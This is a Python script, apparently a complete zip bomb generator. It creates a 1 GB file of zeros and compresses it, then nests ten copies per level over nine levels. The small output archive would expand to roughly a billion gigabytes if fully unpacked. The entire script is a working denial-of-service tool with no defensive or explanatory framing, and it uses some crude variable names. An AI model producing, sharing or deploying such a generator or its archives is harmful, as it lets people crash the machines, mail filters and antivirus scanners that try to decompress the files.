import os
import sys
import shutil
import zipfile

def NameNoExt(name):
    return name[:name.rfind('.')]

def Extension(name):
    return name[name.rfind('.')+1:]

def GenDummy(name):
    with open(name, "w") as fuck:
        for i in range(1024):
            fuck.write((1024*1024) * '0')

def Compress(name, zip):
    zih = zipfile.ZipFile(zip, mode='w', allowZip64=True)
    zih.write(name,compress_type=zipfile.ZIP_DEFLATED)
    zih.close()

def CopyandComp(name, zip, num):
    zih = zipfile.ZipFile(zip, mode='w', allowZip64=True)
    for i in range(num):
        fahName ='%s-%d.%s' % (NameNoExt(name), i, Extension(name))
        shutil.copy(name,fahName)
        zih.write(fahName,compress_type=zipfile.ZIP_DEFLATED)
        os.remove(fahName)
    zih.close()

#En = int(sys.argv[1])
#outzip = sys.argv[2]

En = 9
goon = input("Name of file? ")
outzip = f"{goon}.zip"

DumName = "dummy.txt"
GenDummy(DumName)
Compress(DumName, "1.zip")
decompressSiz = 1
for i in range(1,En+1):
    CopyandComp('%d.zip'%i,'%d.zip'%(i+1),10)
    decompressSiz *= 10
    os.remove('%d.zip' % i)
if os.path.isfile(outzip):
    os.remove(outzip)
os.remove(DumName)
os.rename('%d.zip' % (En + 1), outzip)